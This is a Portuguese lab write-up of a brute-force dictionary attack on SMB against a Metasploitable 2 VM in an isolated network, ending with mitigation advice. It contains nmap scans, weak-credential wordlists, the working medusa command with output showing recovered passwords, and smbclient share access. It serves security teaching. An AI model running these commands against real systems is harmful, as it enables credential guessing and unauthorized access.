# Ataque de Força Bruta em SMB com Medusa e Kali Linux

Projeto prático de segurança da informação demonstrando um ataque de **força bruta (dictionary attack)** contra o serviço **SMB** de uma máquina vulnerável (**Metasploitable 2**), utilizando a ferramenta **Medusa** no **Kali Linux**, seguido da validação de acesso com **smbclient** e de recomendações de mitigação.

> ⚠️ **Aviso legal:** todos os testes foram executados em um **ambiente de laboratório isolado e controlado**, em máquinas virtuais de minha propriedade, em uma rede privada sem acesso à internet. Técnicas de força bruta só podem ser utilizadas contra sistemas que você possui ou para os quais tem autorização expressa. O uso contra sistemas de terceiros é crime.

---

## 📑 Índice

1. [Objetivo](#-objetivo)
2. [Ambiente utilizado](#-ambiente-utilizado)
3. [Etapa 1 — Configuração do ambiente](#-etapa-1--configuração-do-ambiente)
4. [Etapa 2 — Reconhecimento (nmap)](#-etapa-2--reconhecimento-nmap)
5. [Etapa 3 — Criação das wordlists](#-etapa-3--criação-das-wordlists)
6. [Etapa 4 — Ataque de força bruta com Medusa](#-etapa-4--ataque-de-força-bruta-com-medusa)
7. [Etapa 5 — Validação do acesso (smbclient)](#-etapa-5--validação-do-acesso-smbclient)
8. [Análise crítica e mitigação](#-análise-crítica-e-mitigação)
9. [Conclusão](#-conclusão)

---

## 🎯 Objetivo

Simular um cenário corporativo mal configurado, no qual um servidor expõe o serviço SMB com **credenciais fracas**, e demonstrar como um atacante pode:

- Descobrir os serviços expostos (reconhecimento);
- Enumerar usuários e preparar listas de senhas comuns;
- Executar um ataque de força bruta automatizado contra o SMB;
- Validar o acesso obtido;
- Propor medidas de prevenção.

---

## 🖥️ Ambiente utilizado

| Componente | Função | IP |
|---|---|---|
| **Kali Linux** | Máquina atacante | `192.168.56.51` |
| **Metasploitable 2** | Máquina alvo (vulnerável) | `192.168.56.50` |
| **VirtualBox** | Virtualização | — |
| Rede | **Host-Only** (privada, isolada) | `192.168.56.0/24` (Classe C) |

**Ferramentas:** `nmap`, `medusa`, `smbclient`

A rede escolhida é uma rede **privada Classe C** (`192.168.56.0/24`), em modo **Host-Only**, o que mantém as VMs isoladas de redes externas e da internet — atendendo ao aviso do próprio Metasploitable: *"Never expose this VM to an untrusted network"*.

---

## 🔧 Etapa 1 — Configuração do ambiente

Duas máquinas virtuais foram criadas no VirtualBox e configuradas na **mesma rede Host-Only**, para que pudessem se comunicar entre si de forma isolada.

![Duas VMs rodando](images/duas-vms-rodando.png)

Como a rede Host-Only não possui servidor DHCP, os endereços IP foram atribuídos manualmente.

**No Metasploitable (alvo):**
```bash
sudo ifconfig eth0 192.168.56.50 netmask 255.255.255.0
```

![IP do Metasploitable](images/ip-metasploitable.png)

**No Kali (atacante):**
```bash
sudo ip addr add 192.168.56.51/24 dev eth0
sudo ip link set eth0 up
```

![IP do Kali](images/ip-kali.png)

**Teste de conectividade entre as máquinas:**
```bash
ping -c 4 192.168.56.50
```

Resultado: **0% de perda de pacotes**, confirmando que as máquinas se enxergam na rede.

![Teste de ping](images/ping.png)

---

## 🔍 Etapa 2 — Reconhecimento (nmap)

Antes de qualquer ataque, é necessário descobrir **quais serviços o alvo expõe**. Essa fase de reconhecimento foi feita a partir do Kali, com o `nmap`.

**Varredura de portas abertas:**
```bash
nmap -v 192.168.56.50
```

A varredura revelou dezenas de portas abertas — característica de um sistema propositalmente vulnerável e mal configurado. Entre elas, as portas de interesse para este projeto:

- **139/tcp** — netbios-ssn (SMB)
- **445/tcp** — microsoft-ds (SMB)

![Nmap portas abertas](images/nmap-portas-abertas.png)

**Varredura de versão dos serviços:**
```bash
nmap -sV 192.168.56.50
```

A varredura de versão confirmou que o serviço SMB é fornecido pelo **Samba smbd 3.X – 4.X (workgroup: WORKGROUP)** — uma versão antiga e conhecida por vulnerabilidades.

![Nmap versão dos serviços](images/nmap-versao-servicos.png)

---

## 📝 Etapa 3 — Criação das wordlists

Foi utilizado um **ataque de dicionário**: em vez de testar todas as combinações possíveis de caracteres (força bruta pura), testamos uma lista curta e direcionada de usuários e senhas prováveis. Os nomes de usuário foram baseados em contas reais enumeradas no alvo.

**Lista de usuários (`usuarios.txt`):**
```
msfadmin
user
service
postgres
root
admin
ftp
```

**Lista de senhas (`senhas.txt`):**
```
msfadmin
password
123456
root
admin
user
service
postgres
12345
```

Os arquivos foram criados diretamente pelo terminal:
```bash
echo msfadmin > usuarios.txt
echo user >> usuarios.txt
# ... (demais entradas)
```

---

## 💥 Etapa 4 — Ataque de força bruta com Medusa

Com as wordlists prontas, o Medusa foi executado contra o serviço SMB do alvo, utilizando o módulo `smbnt`.

```bash
medusa -h 192.168.56.50 -U usuarios.txt -P senhas.txt -M smbnt
```

**Explicação dos parâmetros:**

| Parâmetro | Função |
|---|---|
| `-h 192.168.56.50` | Host alvo |
| `-U usuarios.txt` | Arquivo com a lista de usuários |
| `-P senhas.txt` | Arquivo com a lista de senhas |
| `-M smbnt` | Módulo de ataque ao serviço SMB |

**Resultado — duas credenciais válidas encontradas:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.50 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
ACCOUNT FOUND: [smbnt] Host: 192.168.56.50 User: user     Password: user     [SUCCESS (ADMIN$ - Access Allowed)]
```

![Ataque Medusa](images/ataque-medusa.png)

O ataque foi bem-sucedido: duas contas usavam **o próprio nome de usuário como senha** (`msfadmin/msfadmin` e `user/user`), e ambas concederam acesso ao compartilhamento administrativo (`ADMIN$`).

---

## ✅ Etapa 5 — Validação do acesso (smbclient)

Encontrar a credencial não basta — é preciso **comprovar** que ela realmente dá acesso. Para isso, foi utilizado o `smbclient`.

**Listagem dos compartilhamentos do alvo:**
```bash
smbclient -L //192.168.56.50/ -U msfadmin
```

A credencial autenticou com sucesso e revelou os compartilhamentos disponíveis (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`), além de confirmar o servidor **Samba 3.0.20-Debian**.

![Validação de credenciais](images/validacao-credenciais.png)

**Acesso efetivo a um compartilhamento:**
```bash
smbclient //192.168.56.50/tmp -U msfadmin
smb: \> ls
```

Foi possível entrar no compartilhamento `tmp` e **listar os arquivos internos da máquina alvo**, comprovando o comprometimento de ponta a ponta.

![Acesso obtido](images/acesso-obtido.png)

---

## 🛡️ Análise crítica e mitigação

### Por que o ataque funcionou?

O comprometimento foi possível devido a uma combinação de más práticas:

- **Senhas fracas e previsíveis** — contas com a senha igual ao nome de usuário;
- **Serviço desatualizado** — Samba 3.0.20, com vulnerabilidades conhecidas;
- **Ausência de bloqueio de tentativas** — o SMB aceitou tentativas ilimitadas de login sem travar a conta;
- **Exposição desnecessária de serviços** — dezenas de portas abertas sem necessidade.

### Medidas de mitigação

| Problema | Recomendação |
|---|---|
| Senhas fracas | Política de senhas fortes (comprimento mínimo, complexidade, proibição de senha = usuário) |
| Força bruta sem limite | **Bloqueio de conta** após N tentativas e/ou atraso progressivo; monitoramento de logins falhos |
| Serviço desatualizado | Atualização/patch do Samba; desativação de SMBv1 |
| Autenticação simples | Adoção de **MFA (autenticação multifator)** sempre que possível |
| Exposição de serviços | Fechar portas não utilizadas; segmentação de rede; firewall |

### E na era da IA e do MFA, ferramentas clássicas ainda importam?

Sim. Embora autenticação federada e **MFA** tornem a força bruta ineficaz em ambientes modernos bem configurados, uma enorme quantidade de **sistemas legados e mal configurados** — como servidores internos, dispositivos IoT e serviços esquecidos — ainda dependem apenas de usuário e senha. Ferramentas como o Medusa continuam sendo essenciais em **auditorias de segurança** para identificar exatamente esses pontos fracos **antes** que um atacante real o faça. O entendimento do ataque é a base da defesa.

---

## 🏁 Conclusão

Este projeto demonstrou, de ponta a ponta, um ataque de força bruta contra o serviço SMB:

1. Montagem de um laboratório isolado (Kali + Metasploitable 2 em rede Host-Only);
2. Reconhecimento dos serviços com nmap;
3. Criação de wordlists direcionadas;
4. Execução do ataque com Medusa — **duas credenciais comprometidas**;
5. Validação do acesso com smbclient;
6. Proposta de medidas de mitigação.

O exercício reforça uma lição central da segurança da informação: **senhas fracas continuam sendo uma das portas de entrada mais exploradas**, e a defesa começa por compreender como o ataque funciona.

---

*Projeto desenvolvido para fins educacionais no âmbito do desafio de laboratório da DIO.*
